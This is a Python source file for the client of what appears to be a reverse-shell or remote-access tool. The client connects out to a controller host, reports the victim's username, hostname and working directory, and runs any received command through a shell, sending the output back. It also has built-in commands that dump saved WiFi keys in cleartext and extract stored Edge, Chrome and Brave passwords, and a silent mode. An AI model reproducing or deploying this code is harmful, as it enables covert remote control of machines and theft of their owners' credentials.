from ..Base import TCPBase, console
from .Utils import *
from colorama import Fore
from typing import Literal, Tuple
import subprocess
import platform
import socket
import json
import sys
import os

__all__ = ["Client"]


class Client(TCPBase):
    def __init__(self, IP: str, PORT: int | str, no_stdout: bool = False) -> None:
        self.no_stdout: bool = no_stdout
        super().__init__(IP, PORT)

    def listen(self) -> None:
        try:
            self.socket.connect((self.IP, self.PORT))
            current_dir = os.getcwd()
            username = os.getlogin()
            hostname = socket.gethostname()

            json_data = json.dumps(
                {"pwd": current_dir, "username": username, "hostname": hostname}
            )
            self.socket.send(f"x-t{json_data}".encode())
            if not self.no_stdout:
                sys.stdout.write(
                    console.log(
                        "*",
                        "Connected Successfully",
                        f"""    tcp://{self.IP}:{self.PORT}""",
                    )
                )
            self.__handleCommand()
        except ConnectionRefusedError:
            self.__logErrorAndExit(
                f"Cannot connect to the Host '{self.IP}:{self.PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'",
                "ConnectionError",
            )
        except Exception as e:
            self.__logErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(self) -> None:
        while True:
            command = self.read(self.socket).strip()
            if not command:
                return

            if not self.no_stdout:
                self.styled_print(
                    f"{Fore.CYAN}{command}", "Command Received ->", "okay", 1
                )

            if command.startswith("!"):
                command = command.lstrip().removeprefix("!").lstrip()

            if (
                command in SERVER_ONLY_COMMANDS
                or command.split(" ")[0] in SERVER_ONLY_COMMANDS
            ):
                self.__handleServerOnlyCommands(command)

            elif (
                command in CLIENT_SPECIFIC_COMMANDS
                or command.split(" ")[0] in CLIENT_SPECIFIC_COMMANDS
            ):
                self.__handleClientSpecificCommands(command)

            elif (
                command in APP_SPECIFIC_COMMANDS
                or command.split(" ")[0] in APP_SPECIFIC_COMMANDS
            ):
                self.__handleAppSpecificCommands(command)

            elif command in UNIVERSAL_COMMANDS:
                self.__handleUniversalCommands(command)

            else:
                self.execute_shell(command, True)

    def __handleServerOnlyCommands(self, command: str) -> None:
        """This method executes the commands with out responding output to the server.

        Args:
            command (str): Command that is to be executed.
        """
        lowercased_command = command.lower()

        if lowercased_command == "clean":
            self.terminal_wipe("clean")
            self.send()
        else:
            self.execute_shell(command, True)

    def __handleClientSpecificCommands(self, command: str) -> None:
        lowercased_command = command.lower()
        if lowercased_command == "pwd":
            self.send(os.getcwd())

        elif command.startswith("cd "):
            path = command.removeprefix("cd ").strip()
            try:
                os.chdir(os.path.realpath(path))
                self.send(os.getcwd())
            except Exception as e:
                self.send(f"{e}", "error")

    def __handleAppSpecificCommands(self, command: str) -> None:
        command = command.strip()
        lowercased_command = command.lower()
        isWindows = platform.system() == "Windows"

        if command == "List-WiFi":
            shell_command = (
                "netsh wlan show profile" if isWindows else "nmcli connection show"
            )
            self.execute_shell(shell_command, True)

        elif command.startswith("Get-WiFi"):
            ssid = command.removeprefix("Get-WiFi ")
            shell_command = (
                f"netsh wlan show profile {ssid} key=clear"
                if isWindows
                else f"nmcli --show-secrets connection show {ssid} | grep 802-11-wireless-security.psk:"
            )
            self.execute_shell(shell_command, True)

        elif command == "Browser-Password":
            if isWindows:
                password_extractor = BrowserPasswordExtractor()

                output = {}
                output["Edge"] = password_extractor(
                    *password_extractor.getLocalPath(("Microsoft", "Edge"))
                )
                output["Chrome"] = password_extractor(
                    *password_extractor.getLocalPath(("Google", "Chrome"))
                )
                output["Brave"] = password_extractor(
                    *password_extractor.getLocalPath(("BraveSoftware", "Brave-Browser"))
                )
                self.send(json.dumps(output))
            else:
                output = {"message": "Supports only Windows for now"}
                self.send(json.dumps(output))

    def __handleUniversalCommands(self, command: str) -> None:
        lowercased_command = command.lower()

        if lowercased_command == "exit":
            try:
                self.send(MOD_IDENTIFIER["exited"])
                self.close()
                if not self.no_stdout:
                    print(self.farewellStatement)
                sys.exit(0)
            except Exception as e:
                if not self.no_stdout:
                    print(e)

    def execute_shell(self, command: str, send: bool = False) -> Tuple[bytes, bytes]:
        """Execute shell commands using subprocess module.

        Args:
            command (str): Command to execute
            send (bool, optional): True for sending socket response else false. Defaults to False.

        Returns:
            tuple[bytes, bytes]: Output and Error output.
        """
        process = subprocess.Popen(
            command,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()

        if send:
            if output:
                self.send(output.decode(), "success")
            elif error:
                self.send(error.decode(), "error")
            else:
                self.send()
        return output, error

    def send(
        self,
        message: str = "",
        status: Literal["success", "error"] = "success",
        print_onsuccess: bool = False,
    ) -> bool:
        color = Fore.LIGHTRED_EX if status == "error" else ""
        mod = MOD_IDENTIFIER.get(status, "")
        message_ = mod + color + message
        response = super().send(self.socket, message, print_onsuccess)
        if self.no_stdout:
            return response

        if response:
            self.styled_print(
                f"{Fore.CYAN}\n{message_.removeprefix(mod)}", "Response Sent", "okay", 1
            )
            return True

        self.styled_print(
            f"{Fore.CYAN}Failed to send response back.",
            "Response Failed ->",
            "error",
            1,
        )
        return False

    def close(self) -> None:
        try:
            self.socket.close()
        except OSError:
            ...

    def __logErrorAndExit(self, message: str, heading: str | None = None) -> None:
        if not self.no_stdout:
            self.styled_print(message, heading, "error")
        try:
            self.socket.close()
        except ConnectionAbortedError:
            ...
        sys.exit(1)
